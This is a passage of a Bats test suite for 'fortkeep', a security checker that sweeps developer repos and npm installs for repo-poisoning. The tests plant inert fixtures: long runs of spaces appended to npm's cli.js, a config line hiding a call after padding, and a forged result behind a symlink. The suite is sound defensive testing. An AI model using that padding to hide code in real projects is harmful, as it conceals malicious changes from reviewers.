  jq 'del(.scanner)' "$S" > "$BATS_TEST_TMPDIR/s"; mv "$BATS_TEST_TMPDIR/s" "$S"  # a result stored before this check
  chk GD-RC-01; [ "$(field status)" = FAIL ]; [ "$(field evidence)" = "1 repo-poisoning indicator(s) in 1 repo(s)" ]
}
@test "GD-RC-01 a stored sweep that didn't finish is swept again, never reused" {
  repo "$HOME/dev/app"; S="$HOME/.config/fortkeep/repo-sweep.json"
  FORTKEEP_SWEEP_TIMEOUT=1 sweep; [ "$(field status)" = ERROR ]; [ "$(jq -r .status "$S")" = ERROR ]
  chk GD-RC-01; [ "$(field status)" = PASS ]; [ "$(field evidence)" = "1 repo(s) swept, none flagged" ]
  chk GD-RC-01; [[ "$(field evidence)" == *"(weekly sweep, 0 day(s) ago)" ]]  # a finished one is reused
}
@test "GD-RC-01 a stored result dated more than a day ahead is ERROR, not a PASS that never goes stale" {
  repo "$HOME/dev/app"; S="$HOME/.config/fortkeep/repo-sweep.json"
  sweep; [ "$(field status)" = PASS ]
  jq '.time += 3600' "$S" > "$BATS_TEST_TMPDIR/s"; mv "$BATS_TEST_TMPDIR/s" "$S"
  chk GD-RC-01; [ "$(field status)" = PASS ]; [[ "$(field evidence)" == *"(weekly sweep, 0 day(s) ago)" ]]  # clock skew
  jq '.time += 2 * 86400' "$S" > "$BATS_TEST_TMPDIR/s"; mv "$BATS_TEST_TMPDIR/s" "$S"
  chk GD-RC-01; [ "$(field status)" = ERROR ]; [[ "$(field evidence)" == *"dated in the future"* ]]
}
@test "GD-RC-01 never reads or writes its stored result through a symlink" {
  repo "$HOME/dev/app"; S="$HOME/.config/fortkeep/repo-sweep.json"; E="$BATS_TEST_TMPDIR/elsewhere"; mkdir -p "$E" "${S%/*}"
  jq -nc --argjson t "$(date +%s)" '{status: "PASS", evidence: "forged", note: "", time: $t}' > "$E/r.json"; ln -s "$E/r.json" "$S"
  chk GD-RC-01; [ "$(field status)" = ERROR ]; [[ "$(field evidence)" == *"isn't a plain file"* ]]; [[ "$output" != *forged* ]]
  sweep; [ "$(field status)" = PASS ]; [[ "$(field note)" == *"Could not store this result"* ]]; [[ "$(jq -r .evidence "$E/r.json")" = forged ]]
  rm "$S"; ln -s "$E/t.json" "$S.tmp"
  sweep; [ "$(field status)" = PASS ]; [[ "$(field note)" == *"Could not store this result"* ]]; [ ! -e "$E/t.json" ]; [ ! -e "$S" ]
  rm -f "$S.tmp"; rm -r "${S%/*}"; ln -s "$E" "${S%/*}"
  sweep; [ "$(field status)" = PASS ]; [[ "$(field note)" == *"Could not store this result"* ]]; [ ! -e "$E/repo-sweep.json" ]
}
@test "GD-RC-01 names a repo too large to read in full, which it scans only for config, hook and agent files" {
  repo "$HOME/dev/big"; mkdir "$HOME/dev/big/f"; (cd "$HOME/dev/big/f" && touch $(seq 1 5001)); commit "$HOME/dev/big"
  chk GD-RC-01; [ "$(field status)" = PASS ]
  [[ "$(field note)" == "1 repo(s) over 5000 files had only their config, hook and agent files scanned: "*"/dev/big." ]]
  sweep; [ "$(field status)" = PASS ]; [ -z "$(field note)" ]   # the weekly run has the time to read up to 20000 in full
  (cd "$HOME/dev/big/f" && touch $(seq 5002 20001)); commit "$HOME/dev/big"
  sweep; [[ "$(field note)" == "1 repo(s) over 20000 files had only their config, hook and agent files scanned: "*"/dev/big." ]]
}
@test "GD-RC-01 also checks npm's own cli.js, in a version manager's install or behind the npm on PATH" {
  C="$HOME/.nvm/versions/node/v22.0.0/lib/node_modules/npm/lib/cli.js"; mkdir -p "${C%/*}"; echo "require('./cli-entry.js')" > "$C"
  sweep; [ "$(field status)" = PASS ]; [ "$(field evidence)" = "0 repo(s) and 1 npm install(s) swept, none flagged" ]
  head -c 5000 /dev/zero | tr '\0' ' ' >> "$C"
  sweep; [ "$(field status)" = FAIL ]; [ "$(field evidence)" = "1 repo-poisoning indicator(s) in 1 repo(s) or npm install(s)" ]
  [[ "$(field note)" == *"/npm/lib/cli.js:lib/cli.js (npm's cli.js is 5026 bytes"* ]]
  rm -rf "$HOME/.nvm"; P="$BATS_TEST_TMPDIR/pkg/npm"; mkdir -p "$P/bin" "$P/lib"; : > "$P/bin/npm-cli.js"
  head -c 5000 /dev/zero | tr '\0' ' ' > "$P/lib/cli.js"; ln -s "$P/bin/npm-cli.js" "$BATS_TEST_TMPDIR/bin/npm"
  sweep; [ "$(field status)" = FAIL ]; [[ "$(field note)" == *"/pkg/npm/lib/cli.js:lib/cli.js (npm's cli.js is 5000 bytes"* ]]
}
@test "GD-RC-01 finds the npm on the person's PATH (FORTKEEP_USER_PATH), not only on the one fortkeep runs with" {
  P="$BATS_TEST_TMPDIR/pkg/npm"; mkdir -p "$P/bin" "$P/lib" "$BATS_TEST_TMPDIR/user-bin"; : > "$P/bin/npm-cli.js"
  head -c 5000 /dev/zero | tr '\0' ' ' > "$P/lib/cli.js"; ln -s "$P/bin/npm-cli.js" "$BATS_TEST_TMPDIR/user-bin/npm"
  FORTKEEP_USER_PATH="$BATS_TEST_TMPDIR/user-bin:/usr/bin:/bin" sweep
  [ "$(field status)" = FAIL ]; [[ "$(field note)" == *"/pkg/npm/lib/cli.js:lib/cli.js (npm's cli.js is 5000 bytes"* ]]
}
rc_tree() {  # a fortkeep copy whose one control is GD-RC-01, so accept answers are recorded beside it, as in a real copy
  T="$BATS_TEST_TMPDIR/tree"; mkdir -p "$T/fixes/files"
  cp -R "$REPO/checks" "$T/"; cp "$REPO/fixes/files/git-scan-new-files" "$T/fixes/files/"
  export FORTKEEP_REPO="$T" FORTKEEP_CONTROLS="$T/controls.json"
  jq '[.[] | select(.id == "GD-RC-01")]' "$REPO/controls/controls.json" > "$FORTKEEP_CONTROLS"
}
review() { "$T/checks/run.sh" "$@" >/dev/null 2>&1 && output="$(jq -c '.results[0]' "$FORTKEEP_REPORTS/latest/results.json")"; }  # [--weekly] — GD-RC-01's result
accept_rc() { mkdir -p "$T/reports/.approvals"; printf '%s\n' "$1" > "$T/reports/.approvals/GD-RC-01.accept"; "$T/checks/accept.sh" GD-RC-01 "$1"; }  # REASON
@test "GD-RC-01 accepted holds for the findings shown then, from the stored sweep too, and in a new worktree of that repo" {
  rc_tree; repo "$HOME/dev/app"; gap "$HOME/dev/app"
  review --weekly; [ "$(field status)" = FAIL ]
  out="$(accept_rc "our own scanner rules")"   # it names every finding it records
  [[ "$out" == *"for these 1 finding(s) only"* ]]; [[ "$out" == *"/dev/app:postcss.config.js:1 (code hidden after a long run of spaces"* ]]
  review; [ "$(field status)" = ACCEPTED ]; [ "$(field note)" = "our own scanner rules" ]
  git -C "$HOME/dev/app" worktree add -q -b wt "$HOME/dev/app-wt"
  review --weekly; [ "$(field status)" = ACCEPTED ]
}
@test "GD-RC-01 a finding new since the accept fails again, saying how many are new, from the stored sweep too; so does a sweep that stopped running" {
  rc_tree; repo "$HOME/dev/app"; gap "$HOME/dev/app"
  review --weekly; accept_rc "harmless"
  printf 'x;%60sy()\n' '' > "$HOME/dev/app/tailwind.config.js"; commit "$HOME/dev/app"
  review --weekly; [ "$(field status)" = FAIL ]
  [[ "$(field note)" == "1 finding(s) here are new since you accepted this control on $(date -u +%F): "*"/if-red"* ]]
  review; [ "$(field status)" = FAIL ]
  accept_rc "both harmless"; review; [ "$(field status)" = ACCEPTED ]
  jq '.time -= 9 * 86400' "$HOME/.config/fortkeep/repo-sweep.json" > "$BATS_TEST_TMPDIR/s"; mv "$BATS_TEST_TMPDIR/s" "$HOME/.config/fortkeep/repo-sweep.json"
  review; [ "$(field status)" = FAIL ]; [[ "$(field evidence)" == "The weekly sweep hasn't run"* ]]
  run accept_rc "laptop was off"; [ "$status" -eq 2 ]; [[ "$output" == *"nothing accepted"* ]]
}
@test "GD-RC-01 an accept recorded before accepts listed findings no longer holds, and says to accept again" {
  rc_tree; repo "$HOME/dev/app"; gap "$HOME/dev/app"
  echo '{"GD-RC-01":{"reason":"r","date":"2026-01-01"}}' > "$FORTKEEP_ACCEPTED"
  review --weekly; [ "$(field status)" = FAIL ]
  [[ "$(field note)" == "You accepted this control on 2026-01-01 as a whole; "*"accept again"*"/if-red"* ]]
}
@test "GD-GT-01 never looks for a signing key inside a private folder, and says one was excluded" {
  printf 'export PATH="%s:/usr/bin:/bin:/usr/sbin:/sbin"\n' "$BATS_TEST_TMPDIR/bin" > "$HOME/.zlogin"
  mkdir -p "$HOME/keys"; echo "$HOME/keys" > "$FORTKEEP_PRIVATE_PATHS"
  git config --global gpg.format ssh; git config --global user.signingkey "~/keys/absent.pub"; git config --global commit.gpgsign true
  chk GD-GT-01; [ "$(field status)" = PASS ]; [[ "$(field note)" == *"a private folder was excluded"* ]]; [[ "$output" != *keys* ]]
}
